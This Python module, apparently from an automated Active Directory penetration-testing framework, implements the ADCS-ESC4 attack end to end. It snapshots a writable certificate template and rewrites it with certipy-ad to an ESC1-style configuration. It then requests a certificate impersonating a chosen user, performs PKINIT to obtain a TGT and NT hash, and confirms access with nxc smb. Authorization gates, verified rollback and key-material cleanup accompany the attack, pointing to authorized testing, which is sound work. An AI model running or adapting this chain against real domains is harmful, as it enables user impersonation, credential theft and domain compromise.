"""ADCS-ESC4: rewrite a controlled template, enroll, and restore its configuration.

The Certipy 5 command first saves the original configuration and applies its
ESC1 default. Rollback writes the saved JSON and independently saves a fresh
snapshot; equality of the two snapshots verifies restoration. Certificate key
material is removed separately. GOAD proved the full path on 2026-11-29.
"""
from __future__ import annotations

import json
import re
from pathlib import Path

from .. import netresolve, proof
from ..recommend import values
from ._adcs_request_common import ADCSRequestExecutor
from ._reveal_common import pkinit_hashes
from ._rollback_common import key_material_obligation, key_material_paths
from .adcs_esc1 import _RE_REQ_ISSUED, _RE_AUTH_OK, _RE_NXC_PWNED, _RE_NXC_AUTH_OK
from .base import StepRecord, redact_argv


_RE_TEMPLATE_WRITE_OK = re.compile(r"Successfully updated", re.I)


class ADCSESC4Executor(ADCSRequestExecutor):
    """ESC4: writable certificate-template ACL -> push ESC1-style config -> enroll -> RESTORE."""

    technique = "ADCS-ESC4"
    verified_recipe = True
    template_default = "ESC4"
    template_description = ("The certificate template whose PKI configuration will be "
                            "rewritten (an ESC4 writable-ACL template).")
    recipe_ref = ("GOAD-verified ADCS-ESC4: certipy-ad template -template <T> "
                  "-save-configuration <original.json> ; certipy-ad template "
                  "-write-default-configuration -no-save -force ; certipy-ad req "
                  "-template <T> -upn <impersonate> -> auth (PKINIT) "
                  "-> nxc smb --use-kcache ; "
                  "ROLLBACK certipy-ad template -write-configuration <original.json> "
                  "+ compare fresh snapshot with original + destroy "
                  "issued key material")

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        dc = ctx.config.dc_ip
        scheme = f" -ldap-scheme {v['ldap_scheme']}" if v.get("ldap_scheme") else ""
        return [
            f"certipy-ad template -u <op>@{ctx.config.domain} -p *** -template "
            f"{v['template']} -save-configuration <original.json>   (save original)",
            f"certipy-ad template -u <op>@{ctx.config.domain} -p *** -template "
            f"{v['template']} -write-default-configuration -no-save -force "
            "(push ESC1-style config)",
            f"certipy-ad req -u <op>@{ctx.config.domain} -p *** -dc-ip {dc} -ca {v['ca']} "
            f"-template {v['template']} -upn {v['impersonate']}@{ctx.config.domain} "
            f"-target {v['ca_host']}{scheme}   (issue cert -> pfx + serial)",
            f"certipy-ad auth -pfx *** -dc-ip {dc}   (PKINIT -> TGT + NT hash)",
            f"nxc smb {v['target_host']} --use-kcache   (ticket-backed access = proof)",
            "ROLLBACK: certipy-ad template -write-configuration <original.json> "
            "+ compare fresh snapshot with saved original "
            "+ destroy issued key material",
        ]

    def execute(self, ctx, finding, params):
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        dc = cfg.dc_ip
        template, ca, ca_host = v["template"], v["ca"], v["ca_host"]
        impersonate, target_host = v["impersonate"], v["target_host"]
        ldap_scheme = v.get("ldap_scheme") or ""
        op_auth = self._op_auth_argv(cfg)
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode, note=note))

        # 1) push an ESC1-style config onto the template (MUTATING, gated) ----------
        verdict = ctx.authorizer.authorize(
            "adcs_template_write", {"ca": ca, "template": template})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "adcs_template_write"
            errors.append("gate_denied:adcs_template_write")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "adcs_template_write"

        config_path = out_dir / "adcs-esc4-original.json"
        verify_path = out_dir / "adcs-esc4-restored.json"
        if config_path.exists() or verify_path.exists():
            errors.append("template_snapshot_path_exists")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        # Certipy 5.1 saves twice when -save-configuration and a write are
        # combined, then prompts on the second save even with -force. Snapshot
        # separately and use -no-save for the actual write. Keep filenames
        # relative to cwd: Certipy sanitizes absolute output paths.
        snapshot_argv = ["certipy-ad", "template", *op_auth, "-dc-ip", dc,
                         "-template", template, "-save-configuration",
                         config_path.name]
        res = ctx.runner.run(snapshot_argv, timeout=cfg.tool_timeout_s,
                             cwd=str(out_dir))
        snapshot_ok = (res.returncode == 0 and config_path.is_file()
                       and "Wrote current configuration" in
                       ((res.stdout or "") + (res.stderr or "")))
        record("template_snapshot", snapshot_argv, res, snapshot_ok)
        if not snapshot_ok:
            errors.append("template_snapshot_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        push_argv = ["certipy-ad", "template", *op_auth, "-dc-ip", dc,
                    "-template", template, "-write-default-configuration",
                    "-no-save", "-force"]
        # Register BEFORE the write: the template-restore obligation AND the
        # key-material snapshot (a cert is issued next) share ONE obligation dict,
        # mirroring ESC1's own single pending-teardown-updated-in-place pattern.
        ctx._pending_teardown = {
            **key_material_obligation(out_dir, ca=ca, serial=None),
            "template": template, "config_path": str(config_path),
            "verify_path": str(verify_path),
        }
        res = ctx.runner.run(push_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        push_out = (res.stdout or "") + (res.stderr or "")
        push_ok = (res.returncode == 0 and config_path.is_file()
                   and bool(_RE_TEMPLATE_WRITE_OK.search(push_out)))
        record("template_push", push_argv, res, push_ok,
              note="template reconfigured" if push_ok else "template push failed")
        if not push_ok:
            errors.append("template_push_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        mutation["applied"] = True                 # the template WAS rewritten

        # 2) request the cert on the now-ESC1-like template --------------------------
        req_argv = ["certipy-ad", "req", *op_auth, "-dc-ip", dc, "-ca", ca,
                    "-template", template, "-upn", f"{impersonate}@{cfg.domain}",
                    "-target", ca_host]
        if ldap_scheme:
            req_argv += ["-ldap-scheme", ldap_scheme]
        res = ctx.runner.run(req_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        req_out = (res.stdout or "") + (res.stderr or "")
        issued_ok = bool(_RE_REQ_ISSUED.search(req_out))
        serial = self._parse_serial(req_out)
        pfx = self._parse_pfx(req_out, out_dir, impersonate)
        ctx._pending_teardown.update(serial=serial, pfx=pfx)
        record("cert_request", req_argv, res, issued_ok,
              note="cert issued" if issued_ok else "request failed")
        if not issued_ok:
            errors.append("cert_request_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # 3) PKINIT with the issued pfx -> TGT + NT hash ------------------------------
        auth_argv = ["certipy-ad", "auth", "-pfx", pfx, "-dc-ip", dc]
        res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        auth_out = (res.stdout or "") + (res.stderr or "")
        artifact["_reveal"].extend(pkinit_hashes(self.technique, impersonate, auth_out))
        auth_ok = bool(_RE_AUTH_OK.search(auth_out))
        ccache = self._parse_ccache(auth_out, out_dir)
        ctx._pending_teardown["ccache"] = ccache
        record("cert_auth", auth_argv, res, auth_ok,
              note="pkinit ok" if auth_ok else "pkinit failed")
        if not auth_ok:
            errors.append("cert_auth_failed")

        # 4) ticket-backed access = the terminal proof --------------------------------
        nxc_ok = False
        if auth_ok:
            nxc_argv = ["nxc", "smb", target_host, "--use-kcache",
                        *netresolve.nxc_kerberos_flags(cfg)]
            res = ctx.runner.run(nxc_argv, timeout=cfg.tool_timeout_s,
                                 env={"KRB5CCNAME": ccache} if ccache else None,
                                 cwd=str(out_dir))
            nxc_out = res.stdout or ""
            nxc_ok = bool(_RE_NXC_PWNED.search(nxc_out) or _RE_NXC_AUTH_OK.search(nxc_out))
            record("nxc_access", nxc_argv, res, nxc_ok,
                  note="pwn3d" if _RE_NXC_PWNED.search(nxc_out) else "auth" if nxc_ok
                  else "access failed")
            if not nxc_ok:
                errors.append("nxc_access_failed")
                diag = netresolve.classify_resolution_failure(
                    cfg, target_host, nxc_out + "\n" + (res.stderr or ""))
                if diag:
                    errors.append(diag)

        cert_used_ok = issued_ok and auth_ok and nxc_ok
        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=cert_used_ok, impersonated=impersonate,
            predicate=(f"abused writable-ACL control over template {template} to push an "
                       f"ESC1-style configuration, issued a certificate from {ca} "
                       f"impersonating {impersonate}@{cfg.domain}, used it for PKINIT, "
                       f"and gained ticket-backed access to {target_host}"),
            proof_token=proof.proof_token("ADCS-ESC4", cfg.domain, ca, template,
                                          impersonate, "cert_pkinit"),
            extra={"ca": ca, "template": template, "ca_host": ca_host},
        )

        # 5) rollback: restore the template config (verified) + destroy key material.
        self._rollback(ctx, ca, template, config_path, mutation, steps, errors, pfx, ccache)
        if mutation["applied"]:
            errors.append(f"advisory:rotate_credentials:{impersonate}@{cfg.domain}")
            if serial:
                errors.append(f"advisory:ca_db_revocation_followup:serial={serial}")

        complete = bool(issued_ok and mutation["rollback"]["performed"])
        return finish_artifact(steps, gate, mutation, terminal_fact, complete, errors)

    def teardown(self, ctx, obligation) -> dict:
        if ctx.authorizer.authorize(
                "rollback", {"ca": obligation.get("ca"),
                             "template": obligation.get("template")}) == "denied":
            return {"performed": False, "verified": False, "method": None}
        restore_ok, absent_confirmed = self._restore_template(
            ctx, obligation.get("template"), obligation.get("config_path"),
            obligation.get("verify_path"))
        key_ok = self._destroy_key_material(key_material_paths(obligation), [])
        return {"performed": True,
               "verified": bool(restore_ok and absent_confirmed and key_ok),
               "method": "restore original template configuration (verified read-back) "
                         "+ destroy issued-cert key material"}

    def _rollback(self, ctx, ca, template, config_path, mutation, steps, errors,
                 pfx, ccache) -> None:
        if not mutation["applied"]:
            return
        if ctx.authorizer.authorize(
                "rollback", {"ca": ca, "template": template}) == "denied":
            errors.append("gate_denied:rollback")
            return
        mutation["rollback"]["performed"] = True
        mutation["rollback"]["method"] = ("restore original template configuration "
                                          "(verified read-back) + destroy issued-cert "
                                          "key material")
        restore_ok, absent_confirmed = self._restore_template(
            ctx, template, str(config_path), str(Path(ctx.output_dir) /
                                                "adcs-esc4-restored.json"), steps=steps)
        paths = [p for p in (pfx, ccache) if p]
        if ctx._pending_teardown is not None:
            paths.extend(key_material_paths(ctx._pending_teardown))
        key_ok = self._destroy_key_material(list(dict.fromkeys(paths)), steps)
        mutation["rollback"]["verified"] = bool(restore_ok and absent_confirmed and key_ok)
        if not mutation["rollback"]["verified"]:
            errors.append("rollback_unverified")

    def _restore_template(self, ctx, template, config_path, verify_path, steps=None):
        """Restore and compare a fresh template snapshot with the saved original."""
        steps = steps if steps is not None else []
        cfg = ctx.config
        op_auth = self._op_auth_argv(cfg)
        if not config_path or not Path(config_path).is_file():
            return False, False
        restore_argv = ["certipy-ad", "template", *op_auth, "-dc-ip", cfg.dc_ip,
                        "-template", template, "-write-configuration", config_path,
                        "-no-save", "-force"]
        res = ctx.runner.run(restore_argv, timeout=cfg.tool_timeout_s)
        restore_out = (res.stdout or "") + (res.stderr or "")
        restore_ok = res.returncode == 0 and bool(_RE_TEMPLATE_WRITE_OK.search(restore_out))
        steps.append(StepRecord(name="restore_template", ok=restore_ok,
                                argv_display=redact_argv(restore_argv),
                                returncode=res.returncode,
                                note="template restored" if restore_ok else "restore failed"))
        verify_argv = ["certipy-ad", "template", *op_auth, "-dc-ip", cfg.dc_ip,
                       "-template", template, "-save-configuration",
                       Path(verify_path).name]
        res = ctx.runner.run(verify_argv, timeout=cfg.tool_timeout_s,
                             cwd=str(Path(verify_path).parent))
        try:
            original = json.loads(Path(config_path).read_text())
            restored = json.loads(Path(verify_path).read_text())
            absent_confirmed = res.returncode == 0 and original == restored
        except (OSError, ValueError, TypeError):
            absent_confirmed = False
        steps.append(StepRecord(name="confirm_template_restored", ok=absent_confirmed,
                                argv_display=redact_argv(verify_argv), returncode=res.returncode,
                                note="template config equals saved original" if absent_confirmed
                                else "restore not confirmed"))
        return restore_ok, absent_confirmed
